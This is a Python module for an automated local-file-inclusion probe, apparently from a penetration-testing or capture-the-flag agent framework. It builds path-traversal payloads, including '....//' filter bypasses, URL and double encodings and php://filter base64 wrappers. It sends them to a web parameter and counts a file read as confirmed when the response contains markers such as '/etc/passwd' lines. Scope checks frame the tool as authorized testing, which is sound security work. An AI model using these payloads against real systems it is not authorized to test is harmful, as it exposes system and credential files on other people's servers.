"""Generic local-file-inclusion probing.

This tool is deliberately target-agnostic: the caller supplies the endpoint,
parameter name and candidate file paths.  The tool generates common traversal
encodings, compares each response against a missing-file baseline, and only
records a ``primitive`` when a caller-supplied marker is present in a complete
raw target response.

It never submits flags and never treats a reflected payload or a catch-all
front controller as file disclosure.
"""
from __future__ import annotations

import hashlib
import json
import secrets
from typing import Any
from urllib.parse import quote, urljoin, urlsplit

import httpx

from ..contracts import (
    ObservationSource,
    RetryPolicy,
    RiskLevel,
    ScopeCheck,
    SideEffectClass,
    ToolResult,
    ToolResultStatus,
    ToolSpec,
)
from ..cookies import get_jar
from ..redaction import redact_url
from ..timeutil import utc_now
from .base import BaseTool, ToolContext
from .http_common import checked_headers as _checked_headers
from .http_common import cookie_header

_DEFAULT_ENCODINGS = [
    "plain",
    "nest_dot",
    "absolute",
    "url_encoded",
    "double_encoded",
    "path_info",
    "wrapper_filter",
]
_DEFAULT_DEPTHS = [3, 4, 5, 6, 7, 8]
_DEFAULT_MARKERS = ["root:x:0:0"]
_WRAPPER_BLOCK_MARKERS = (
    "非法协议",
    "illegal protocol",
    "protocol not allowed",
    "wrapper is not allowed",
)


def _raw_response_bytes(response: httpx.Response, body: bytes) -> bytes:
    version = response.http_version or "HTTP/1.1"
    head = f"{version} {response.status_code} {response.reason_phrase}\r\n"
    for name, value in response.headers.multi_items():
        head += f"{name}: {value}\r\n"
    head += "\r\n"
    return head.encode("iso-8859-1", errors="replace") + body


def _payload_variants(target: str, encoding: str, depths: list[int]) -> list[str]:
    """Return payloads for one target/encoding pair.

    ``....//`` collapses back to ``../`` after a naive single-pass
    ``str_replace('../', '')`` filter.  The other variants are standard
    encoding/path-normalisation probes, not target-specific strings.
    """
    path = target.lstrip("/")
    variants: list[str] = []
    if encoding == "plain":
        variants.append(target)
    elif encoding == "absolute":
        variants.append(target if target.startswith("/") else "/" + target)
    elif encoding == "nest_dot":
        for depth in depths:
            variants.append(("....//" * depth) + path)
    elif encoding == "url_encoded":
        variants.extend(
            [
                "%2e%2e%2f" * 4 + path,
                "..%2f" * 4 + path,
                "%2e%2e/" * 4 + path,
            ]
        )
    elif encoding == "double_encoded":
        variants.extend(
            [
                "%252e%252e%252f" * 4 + path,
                "..%252f" * 4 + path,
                "%252e%252e/" * 4 + path,
            ]
        )
    elif encoding == "path_info":
        variants.extend(
            [
                "/" + path + "/..",
                "/." + target,
                target + "/.",
            ]
        )
    elif encoding == "wrapper_filter":
        variants.extend(
            [
                "php://filter/convert.base64-encode/resource=" + target,
                "PHP://filter/convert.base64-encode/resource=" + target,
                "Php://Filter/convert.base64-encode/resource=" + target,
                "php://filter/resource=" + target,
            ]
        )
    return [item for item in variants if item]


class HttpLfiTool(BaseTool):
    def __init__(self) -> None:
        super().__init__(
            ToolSpec(
                tool_id="http.lfi_probe",
                planning={
                    "purpose": "file-read-discovery",
                    "consumes": ["endpoint"],
                    "produces": "primitive",
                    "estimated_calls": 1,
                },
                version="1",
                description=(
                    "在授权 HTTP 端点的单个参数上测试通用 LFI/路径穿越形态；"
                    "先取不存在值的基线，再按 plain/nest_dot/absolute/编码/wrapper 变体"
                    "请求，用成功 marker 与基线差异区分真实读取、反射、catch-all 和拦截。"
                    "只在完整原始响应命中 marker 时保存 exact request 与 primitive。"
                ),
                input_schema={
                    "type": "object",
                    "additionalProperties": False,
                    "properties": {
                        "url": {
                            "type": "string",
                            "minLength": 1,
                            "pattern": "^https?://",
                            "description": "端点 URL；参数由 param_name 注入",
                        },
                        "method": {"type": "string", "enum": ["GET", "POST"]},
                        "param_name": {"type": "string", "minLength": 1},
                        "param_location": {
                            "type": "string",
                            "enum": ["query", "body", "json"],
                        },
                        "targets": {
                            "type": "array",
                            "minItems": 1,
                            "maxItems": 50,
                            "items": {"type": "string", "minLength": 1},
                            "description": "候选文件路径；由调用方/通用字典提供",
                        },
                        "encodings": {
                            "type": "array",
                            "minItems": 1,
                            "items": {
                                "type": "string",
                                "enum": [
                                    "plain",
                                    "nest_dot",
                                    "absolute",
                                    "url_encoded",
                                    "double_encoded",
                                    "path_info",
                                    "wrapper_filter",
                                ],
                            },
                        },
                        "depths": {
                            "type": "array",
                            "items": {"type": "integer", "minimum": 1, "maximum": 12},
                        },
                        "baseline_value": {"type": "string"},
                        "success_markers": {
                            "type": "array",
                            "items": {"type": "string", "minLength": 1},
                        },
                        "max_requests": {
                            "type": "integer",
                            "minimum": 1,
                            "maximum": 400,
                        },
                        "timeout_seconds": {
                            "type": "number",
                            "minimum": 0.1,
                            "maximum": 120,
                        },
                        "headers": {
                            "type": "object",
                            "additionalProperties": {"type": "string"},
                        },
                        "cookies": {
                            "type": "object",
                            "additionalProperties": {"type": "string"},
                        },
                        "follow_redirects": {"type": "boolean"},
                        "verify_tls": {"type": "boolean"},
                    },
                    "required": [
                        "url",
                        "method",
                        "param_name",
                        "param_location",
                        "targets",
                        "encodings",
                    ],
                },
                output_schema={
                    "type": "object",
                    "properties": {
                        "preview": {"type": "string"},
                        "artifact_refs": {"type": "array"},
                        "primitive": {"type": ["object", "null"]},
                        "results": {"type": "array"},
                    },
                    "required": ["preview", "artifact_refs", "results"],
                },
                risk_level=RiskLevel.NETWORK,
                scope_tags=["authorized_target"],
                scope_check=ScopeCheck.HTTP_URL,
                evidence_class=ObservationSource.TARGET_DIRECT,
                default_timeout_seconds=30,
                max_output_bytes=1_048_576,
                max_preview_bytes=16384,
                side_effect_class=SideEffectClass.NONE,
                retry_policy=RetryPolicy(
                    retryable=False, max_retries=0, idempotency_required=True
                ),
                requires_authorization=False,
                sandbox_profile="network-scoped",
                contract_test_ref="tests/contracts/test_lfi_tool.py",
            )
        )

    @staticmethod
    def _request_kwargs(
        args: dict[str, Any], payload: str
    ) -> dict[str, Any]:
        location = str(args["param_location"])
        name = str(args["param_name"])
        if location == "query":
            return {"params": {name: payload}}
        if location == "json":
            return {"json": {name: payload}}
        return {"data": {name: payload}}

    def _send(
        self,
        client: httpx.Client,
        args: dict[str, Any],
        ctx: ToolContext,
        payload: str,
        *,
        headers: dict[str, str],
        follow_redirects: bool,
    ) -> httpx.Response:
        kwargs = self._request_kwargs(args, payload)
        return client.request(
            str(args["method"]).upper(),
            str(args["url"]),
            headers=headers,
            follow_redirects=follow_redirects,
            **kwargs,
        )

    def execute(self, args: dict[str, Any], ctx: ToolContext) -> ToolResult:
        started = utc_now()
        action_id = str(ctx.options.get("action_id", ""))
        url = str(args["url"]).strip()
        method = str(args["method"]).upper()
        targets = [str(item).strip() for item in args.get("targets") or [] if str(item).strip()]
        encodings = [str(item) for item in args.get("encodings") or _DEFAULT_ENCODINGS]
        depths = [int(item) for item in args.get("depths") or _DEFAULT_DEPTHS]
        success_markers = [
            str(item) for item in args.get("success_markers") or _DEFAULT_MARKERS
        ]
        max_requests = int(args.get("max_requests") or 200)
        timeout = float(args.get("timeout_seconds") or self.spec().default_timeout_seconds)
        remaining = ctx.remaining_seconds()
        if remaining is not None:
            timeout = max(0.1, min(timeout, remaining))
        follow_redirects = bool(args.get("follow_redirects", False))
        verify_tls = bool(args.get("verify_tls", True))
        if not ctx.scope.allow_insecure_tls and verify_tls is False:
            return self._error(
                action_id,
                code="insecure_tls_not_authorized",
                message="verify_tls=false is not authorized by the scope",
                started_at=started,
            )
        try:
            headers = _checked_headers(args.get("headers") or {})
        except ValueError as exc:
            return self._error(
                action_id, code="invalid_arguments", message=str(exc), started_at=started
            )
        explicit_cookies = {
            str(k): str(v) for k, v in (args.get("cookies") or {}).items()
        }
        allowed, reason = ctx.scope_checker.check_url(url, ctx.scope)
        if not allowed:
            return self._error(
                action_id, code="scope_rejected", message=reason, started_at=started
            )

        jar = get_jar(ctx)
        baseline_value = str(
            args.get("baseline_value") or ("zz-nonexist-" + secrets.token_hex(8))
        )
        results: list[dict[str, Any]] = []
        artifact_refs: list[Any] = []
        primitive: dict[str, Any] | None = None
        baseline: dict[str, Any] | None = None
        sent = 0
        try:
            with httpx.Client(
                trust_env=False,
                timeout=httpx.Timeout(timeout),
                follow_redirects=follow_redirects,
                verify=verify_tls,
            ) as client:
                def request_once(payload: str) -> tuple[httpx.Response, bytes, bytes]:
                    request_headers = dict(headers)
                    cookie = cookie_header(jar, url, explicit_cookies)
                    if cookie:
                        request_headers.setdefault("Cookie", cookie)
                    response = self._send(
                        client,
                        args,
                        ctx,
                        payload,
                        headers=request_headers,
                        follow_redirects=follow_redirects,
                    )
                    body = response.content
                    raw = _raw_response_bytes(response, body)
                    if jar is not None:
                        jar.observe(
                            str(response.url),
                            list(response.headers.get_list("set-cookie")),
                            status_code=response.status_code,
                            location=response.headers.get("location"),
                        )
                    return response, body, raw

                # Missing-file baseline.  This is the catch-all/front-controller
                # control: a real file must differ from it, and a reflected
                # error is not a read.
                base_response, base_body, _ = request_once(baseline_value)
                baseline = {
                    "status": base_response.status_code,
                    "length": len(base_body),
                    "body_sha256": hashlib.sha256(base_body).hexdigest(),
                    "content_type": base_response.headers.get("content-type"),
                }

                for target in targets:
                    for encoding in encodings:
                        for payload in _payload_variants(target, encoding, depths):
                            if sent >= max_requests or ctx.should_cancel():
                                break
                            sent += 1
                            try:
                                response, body, raw = request_once(payload)
                            except httpx.TimeoutException:
                                results.append(
                                    {
                                        "target": target,
                                        "encoding": encoding,
                                        "payload": payload,
                                        "error": "timeout",
                                    }
                                )
                                continue
                            except httpx.HTTPError as exc:
                                results.append(
                                    {
                                        "target": target,
                                        "encoding": encoding,
                                        "payload": payload,
                                        "error": redact_url(str(exc))[:300],
                                    }
                                )
                                continue
                            text = body.decode("utf-8", errors="replace")
                            digest = hashlib.sha256(body).hexdigest()
                            markers_hit = [m for m in success_markers if m in text]
                            reflected = payload in text or quote(payload, safe="") in text
                            classification = "distinct"
                            if markers_hit:
                                classification = "real_read"
                            elif any(marker in text for marker in _WRAPPER_BLOCK_MARKERS):
                                classification = "wrapper_blocked"
                            elif digest == baseline["body_sha256"]:
                                classification = "catch_all"
                            elif response.status_code == 404:
                                classification = "not_found"
                            elif reflected:
                                classification = "reflected"
                            elif response.status_code in {301, 302, 303, 307, 308}:
                                classification = "redirect"
                            ref = self._write_artifact(
                                ctx,
                                raw,
                                media_type=(
                                    response.headers.get("content-type")
                                    or "application/octet-stream"
                                ),
                                observation_source=ObservationSource.TARGET_DIRECT,
                                source_action_id=action_id or None,
                                max_output_bytes=self.spec().max_output_bytes,
                                tainted_values=tuple(markers_hit),
                            )
                            artifact_refs.append(ref)
                            item = {
                                "target": target,
                                "encoding": encoding,
                                "payload": payload,
                                "url": redact_url(str(response.url)),
                                "status": response.status_code,
                                "length": len(body),
                                "body_sha256": digest,
                                "content_type": response.headers.get("content-type"),
                                "location": redact_url(
                                    response.headers.get("location", "")
                                ),
                                "classification": classification,
                                "markers": markers_hit,
                                "reflected": reflected,
                                "artifact_id": ref.artifact_id,
                                "raw_complete": ref.raw_complete,
                                "truncated": ref.truncated,
                            }
                            results.append(item)
                            if (
                                classification == "real_read"
                                and primitive is None
                                and ref.raw_complete
                            ):
                                primitive = {
                                    "primitive_type": "lfi",
                                    "target": target,
                                    "encoding": encoding,
                                    "payload": payload,
                                    "url": str(args["url"]),
                                    "method": method,
                                    "param_name": str(args["param_name"]),
                                    "param_location": str(args["param_location"]),
                                    "headers": headers,
                                    "cookies": explicit_cookies,
                                    "baseline": baseline,
                                    "markers": markers_hit,
                                    "artifact_id": ref.artifact_id,
                                    "exact_request": {
                                        "method": method,
                                        "url": str(args["url"]),
                                        "param_name": str(args["param_name"]),
                                        "param_location": str(args["param_location"]),
                                        "payload": payload,
                                        "headers": headers,
                                        "cookies": explicit_cookies,
                                    },
                                }
                        if sent >= max_requests or ctx.should_cancel():
                            break
                    if sent >= max_requests or ctx.should_cancel():
                        break
        except Exception as exc:
            return self._error(
                action_id,
                code="lfi_probe_error",
                message=redact_url(str(exc)),
                started_at=started,
            )

        if sent == 0:
            return self._error(
                action_id,
                code="no_requests",
                message="no candidate request was sent",
                started_at=started,
            )
        counts: dict[str, int] = {}
        for item in results:
            key = str(item.get("classification") or item.get("error") or "unknown")
            counts[key] = counts.get(key, 0) + 1
        payload = {
            "url": redact_url(url),
            "method": method,
            "param_name": str(args["param_name"]),
            "baseline": baseline,
            "results": results,
            "primitive": primitive,
            "counts": counts,
            "requests_sent": sent,
            "cancelled": ctx.should_cancel(),
        }
        preview_bytes = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        raw_complete = bool(artifact_refs) and all(
            getattr(ref, "raw_complete", False) for ref in artifact_refs
        )
        return ToolResult(
            action_id=action_id,
            tool_id=self.spec().tool_id,
            tool_version=self.spec().version,
            status=ToolResultStatus.OK,
            started_at=started,
            finished_at=utc_now(),
            duration_ms=int((utc_now() - started).total_seconds() * 1000),
            preview=preview_bytes.decode("utf-8")[: self.spec().max_preview_bytes],
            artifact_refs=artifact_refs,
            metadata=payload,
            raw_complete=raw_complete,
        )
